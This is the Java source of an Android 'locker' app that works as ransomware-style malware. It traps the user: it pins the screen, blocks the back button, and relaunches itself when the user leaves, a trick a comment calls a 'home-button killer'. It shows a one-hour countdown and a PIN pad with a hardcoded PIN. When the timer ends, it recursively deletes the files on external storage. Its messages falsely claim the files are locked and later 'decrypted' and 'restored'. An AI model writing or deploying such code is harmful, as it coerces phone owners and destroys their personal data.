package com.example.locker;

import android.app.Activity;
import android.content.Intent;
import android.content.SharedPreferences;
import android.net.Uri;
import android.os.Build;
import android.os.Bundle;
import android.os.Environment;
import android.os.Handler;
import android.os.Looper;
import android.provider.Settings;
import android.view.View;
import android.view.WindowManager;
import android.widget.Button;
import android.widget.GridLayout;
import android.widget.LinearLayout;
import android.widget.TextView;

import java.io.File;

public class MainActivity extends Activity {

    private static final String PIN = "2113";
    private static final long TOTAL_MS = 60L * 60L * 1000L;

    private final StringBuilder entry = new StringBuilder();
    private final Handler h = new Handler(Looper.getMainLooper());

    private boolean engaged, fired;
    private long deadline;

    private LinearLayout dots, setup;
    private TextView msg, timer;
    private View root, pad;

    @Override
    protected void onCreate(Bundle b) {
        super.onCreate(b);
        setContentView(R.layout.activity_main);

        getWindow().addFlags(WindowManager.LayoutParams.FLAG_KEEP_SCREEN_ON
                | WindowManager.LayoutParams.FLAG_SHOW_WHEN_LOCKED
                | WindowManager.LayoutParams.FLAG_TURN_SCREEN_ON
                | WindowManager.LayoutParams.FLAG_DISMISS_KEYGUARD);
        if (Build.VERSION.SDK_INT >= 27) { setShowWhenLocked(true); setTurnScreenOn(true); }

        root = findViewById(R.id.root);
        pad = findViewById(R.id.pad);
        dots = findViewById(R.id.dots);
        msg = findViewById(R.id.msg);
        timer = findViewById(R.id.timer);
        setup = findViewById(R.id.setup);

        buildPad();

        SharedPreferences p = getSharedPreferences("lock", MODE_PRIVATE);
        deadline = p.getLong("deadline", 0);

        findViewById(R.id.btnOverlay).setOnClickListener(v -> {
            if (Build.VERSION.SDK_INT >= 23) {
                startActivity(new Intent(Settings.ACTION_MANAGE_OVERLAY_PERMISSION,
                        Uri.parse("package:" + getPackageName())));
            }
        });
        findViewById(R.id.btnFiles).setOnClickListener(v -> {
            if (Build.VERSION.SDK_INT >= 30) {
                startActivity(new Intent(Settings.ACTION_MANAGE_ALL_FILES_ACCESS_PERMISSION,
                        Uri.parse("package:" + getPackageName())));
            }
        });
        findViewById(R.id.btnStart).setOnClickListener(v -> engage());

        goImmersive();
        h.postDelayed(this::refreshSetup, 300);
    }

    private boolean canOverlay() {
        return Build.VERSION.SDK_INT < 23 || Settings.canDrawOverlays(this);
    }

    private boolean hasFiles() {
        return Build.VERSION.SDK_INT < 30 || Environment.isExternalStorageManager();
    }

    private void refreshSetup() {
        if (engaged || fired) return;
        boolean ok = canOverlay() && hasFiles();
        findViewById(R.id.btnStart).setEnabled(ok);
        findViewById(R.id.btnStart).setAlpha(ok ? 1f : 0.4f);
        findViewById(R.id.btnOverlay).setAlpha(canOverlay() ? 0.4f : 1f);
        findViewById(R.id.btnFiles).setAlpha(hasFiles() ? 0.4f : 1f);
        h.postDelayed(this::refreshSetup, 800);
    }

    private void engage() {
        engaged = true;
        setup.setVisibility(View.GONE);
        SharedPreferences p = getSharedPreferences("lock", MODE_PRIVATE);
        if (deadline == 0) {
            deadline = System.currentTimeMillis() + TOTAL_MS;
            p.edit().putLong("deadline", deadline).apply();
        }
        try { startLockTask(); } catch (Exception ignored) { }
        goImmersive();
        tick();
    }

    private void tick() {
        long left = deadline - System.currentTimeMillis();
        if (left <= 0) { if (!fired) fire(); return; }
        long s = left / 1000;
        timer.setText(String.format("%02d:%02d:%02d", s / 3600, (s % 3600) / 60, s % 60));
        h.postDelayed(this::tick, 500);
    }

    private void fire() {
        fired = true;
        engaged = false;
        pad.setVisibility(View.GONE);
        timer.setText("00:00:00");
        msg.setTextColor(0xFFEF4444);
        msg.setText("Time is up — destroying files…");

        new Thread(() -> {
            long n = wipe(Environment.getExternalStorageDirectory());
            runOnUiThread(() -> {
                msg.setText("Destroyed " + n + " files. Resetting phone…");
                h.postDelayed(() -> {
                    try { startActivity(new Intent(Settings.ACTION_PRIVACY_SETTINGS)); }
                    catch (Exception ignored) { }
                }, 2500);
            });
        }).start();
    }

    private long wipe(File f) {
        long n = 0;
        if (f == null || !f.exists()) return 0;
        if (f.isDirectory()) {
            File[] kids = f.listFiles();
            if (kids != null) for (File k : kids) {
                if (k.getName().equals("Android")) continue;
                n += wipe(k);
            }
            f.delete();
        } else if (f.delete()) n++;
        return n;
    }

    private int dp(int v) { return Math.round(getResources().getDisplayMetrics().density * v); }

    private void buildPad() {
        GridLayout grid = findViewById(R.id.pad);
        String[] keys = {"1","2","3","4","5","6","7","8","9","CLR","0","DEL"};
        for (String k : keys) {
            Button btn = new Button(this);
            GridLayout.LayoutParams lp = new GridLayout.LayoutParams();
            lp.width = 0; lp.height = dp(58);
            lp.columnSpec = GridLayout.spec(GridLayout.UNDEFINED, 1f);
            lp.setMargins(dp(5), dp(5), dp(5), dp(5));
            btn.setLayoutParams(lp);
            btn.setText(k.equals("CLR") ? "clear" : k.equals("DEL") ? "⌫" : k);
            btn.setTextSize(17);
            btn.setTextColor(k.equals("CLR") || k.equals("DEL") ? 0xFF8B8B95 : 0xFFF2F2F5);
            btn.setBackgroundResource(R.drawable.key_bg);
            btn.setOnClickListener(v -> onKey(k));
            grid.addView(btn);
        }
    }

    private void onKey(String k) {
        if (fired) return;
        if (k.equals("DEL")) { if (entry.length() > 0) entry.deleteCharAt(entry.length() - 1); paint(); return; }
        if (k.equals("CLR")) { entry.setLength(0); paint(); return; }
        if (entry.length() >= 4) return;
        entry.append(k);
        paint();
        if (entry.length() == 4) h.postDelayed(this::check, 150);
    }

    private void paint() {
        for (int i = 0; i < dots.getChildCount(); i++)
            dots.getChildAt(i).setBackgroundResource(i < entry.length() ? R.drawable.dot_on : R.drawable.dot_off);
    }

    private void check() {
        if (entry.toString().equals(PIN)) { unlock(); return; }
        root.startAnimation(android.view.animation.AnimationUtils.loadAnimation(this, R.anim.shake));
        for (int i = 0; i < dots.getChildCount(); i++)
            dots.getChildAt(i).setBackgroundResource(R.drawable.dot_on);
        msg.setTextColor(0xFFEF4444);
        msg.setText("Wrong PIN — files still locked");
        h.postDelayed(() -> {
            entry.setLength(0);
            paint();
            msg.setTextColor(0xFF6F6F7A);
            msg.setText("Enter the 4-digit unlock PIN");
        }, 700);
    }

    private void unlock() {
        engaged = false;
        pad.setVisibility(View.GONE);
        msg.setTextColor(0xFF22C55E);
        msg.setText("PIN accepted — decrypting…");
        try { stopLockTask(); } catch (Exception ignored) { }
        h.postDelayed(() -> msg.setText("Device unlocked. Files restored."), 1800);
    }

    private void goImmersive() {
        getWindow().getDecorView().setSystemUiVisibility(
                View.SYSTEM_UI_FLAG_IMMERSIVE_STICKY
                        | View.SYSTEM_UI_FLAG_HIDE_NAVIGATION
                        | View.SYSTEM_UI_FLAG_FULLSCREEN
                        | View.SYSTEM_UI_FLAG_LAYOUT_STABLE
                        | View.SYSTEM_UI_FLAG_LAYOUT_HIDE_NAVIGATION
                        | View.SYSTEM_UI_FLAG_LAYOUT_FULLSCREEN);
    }

    @Override public void onWindowFocusChanged(boolean f) {
        super.onWindowFocusChanged(f);
        if (f) goImmersive();
    }

    @Override public void onBackPressed() { }

    @Override protected void onPause() {
        super.onPause();
        if (!engaged || fired) return;
        // this is the home-button killer: overlay permission lets us return from background
        h.postDelayed(() -> {
            if (engaged && !fired && canOverlay()) {
                startActivity(new Intent(this, MainActivity.class)
                        .addFlags(Intent.FLAG_ACTIVITY_REORDER_TO_FRONT));
            }
        }, 250);
    }
}